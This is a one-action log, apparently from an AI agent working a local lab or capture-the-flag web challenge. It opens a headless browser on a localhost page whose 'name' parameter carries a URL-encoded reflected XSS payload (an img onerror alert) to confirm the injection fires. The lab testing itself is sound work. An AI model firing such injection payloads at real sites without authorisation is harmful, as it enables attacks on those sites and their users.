# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"无 X server，改用 headless 模式打开注入 URL 以捕获 alert 弹窗","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss104","timeout":25,"url":"http://127.0.0.1:33066/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E"},"identifier":"browser_headless_alert"}
```

